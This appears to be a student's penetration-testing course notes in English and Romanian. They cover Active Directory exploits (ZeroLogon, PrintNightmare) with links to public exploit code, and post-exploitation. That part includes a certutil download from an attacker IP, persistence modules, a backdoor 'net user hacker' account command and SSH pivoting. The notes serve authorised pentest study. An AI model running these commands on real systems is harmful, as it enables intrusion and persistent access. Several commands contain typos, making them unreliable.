## Additional Active Directory Attacks:
### Section Overview:
Prezentare generală
• Vulnerabilitățile Active Directory apar în mod constant.

• Câteva vulnerabilități majore recente includ:

 • ZeroLogon

 • PrintNightmare

 • Sam the Admin

• Merită să verifici existența acestor vulnerabilități, dar nu ar trebui să încerci să le exploatezi fără aprobarea clientului

### Abusing ZeroLogon:
What is [ZeroLogon?](https://www.trendmicro.com/en_us/what-is/zerologon.html)

dirkjanm [CVE-2020-1472](https://github.com/dirkjanm/CVE-2020-1472) 

SecuraBV [ZeroLogon Checker](ttps://github.com/SecuraBV/CVE-2020-1472)

### PrintNightmare (CVE-2021-1675):
[cube0x0 RCE](https://github.com/cube0x0/CVE-2021-1675)

[calebstewart LPE](https://github.com/calebstewart/CVE-2021-1675)

#todo try this attack on AC  https://academy.tcm-sec.com/courses/1152300/lectures/33637715

## Active Directory Case Studies:
[AD Case Study #1](https://tcm-sec.com/pentest-tales-001-you-spent-how-much-on-security/) 

[AD Case Study #2](https://tcm-sec.com/pentest-tales-002-digging-deep)

AD Case Study #3 - FNew Macbook Pro Setup Procedure 

## Post Exploitation:
### File Transfers:
- Certutil 
```bash
certutil.exec -urlcache -f http://<IP_addres>/file.txt file.txt
```
- HTTP
```bash
python -m SimpleHttpServer 80
```
- FTP
```bash
python -m pyftpdlib 21 (attacker machine)
```
### Maintaining Access:
• Scripturi de persistență
 • run persistence -h
 • exploit/windows/local/persistence
 • exploit/windows/local/registry_persistence

• Task-uri programate (Scheduled Tasks)
 • run scheduleme
 • run schtaskabuse

• Adăugarea unui utilizator
 • net user hacker password123 /add

### Pivoting:
![README-2025-12-05-15-06-10.png](../../../src/img/README-2025-12-05-15-06-10.png)
```bash
cat /etc/proxychains4.conf #Aici trebuie specificat configuratiea 
ssh -f -N -D 9050 -i pivot root@10.10.155.5 #transmite traficul prin ssh port forwarding
proxychains nmap 10.10.10.5 #traficul o sa merga prin ssh si o cada la noi pe masina pe urma 
proxychains xfreerdp /u:administrator /p:'PASS' /v:10.10.10.225 
proxychains firefox
```

```bash
sudo pip install sshuttle
sshuttle -r root@10.10.155.5 10.10.10.0/24 --ssh-cmd "ssh -i pivot" #putem rula scanari la retea fara proxychains  
```
[chisel](https://github.com/jpillora/chisel) - 

### Cleaning UP:
• Readu sistemul/rețeaua la starea inițială, așa cum era înainte să intri
 • Elimină executabilele, scripturile și fișierele adăugate
 • Elimină malware-ul, rootkit-urile și conturile de utilizator create
 • Resetează setările la configurațiile originale

## Web Application Enumeration, Revisited:

### Installing Go:
```bash
git cloen https://github.com/Dewalt-arch/pimpmykali
cd pimpmykali
./pimpmykali.sh 
#aici trebuie sa alegem ce dorim sa facem instalam reparam sau alt ceva :)
```
###  Finding Subdomains with Assetfinder:
`assetfindr`                    - enumerarea domeniilor și subdomeniilor asociate unui target foarte util în recon pentru bug bounty, OSINT, red teaming, pentesting
```bash
sudo apt install golang -y
go install github.com/tomnomnom/assetfinder@latest
assetfinder -h
assetfinder example.com #Exemplu de rulare
```

### Finding Subdomains with Amass:
[`amass`](https://github.com/owasp-amass/amass)                         -Amass este unul dintre cele mai puternice tool-uri de OSINT + enumerare a rețelelor + descoperire de subdomenii.

### Finding Alive Domains with Httprobe:
`Httprobe`                      -este un tool mic și foarte util creat de tomnomnom, folosit în recon pentru a verifica care subdomenii au HTTP/HTTPS activ.


### Screenshotting Websites with GoWitness:
[GoWitness](https://github.com/sensepost/gowitness) -este un tool creat de SensePost care face Screenshot-uri automate ale website-urilor Crawl minim (poate captura pagini multiple) Inventariere vizuală a subdomeniilor 

### Scripting for automating enumerate:
[sumrecon](https://github.com/thatonetester/sumrecon)

[TCM's modified script](https://pastebin.com/MhE6zXVt)

### Additional Resources:
[The Bug Hunter's Methodolog](https://www.youtube.com/watch?v=uKWu6yhnhbQ)

[Nahamsec Recon Playlist](https://www.youtube.com/watch?v=MIujSpuDtFY&list=PLKAaMVNxvLmAkqBkzFaOxqs3L66z2n8LA)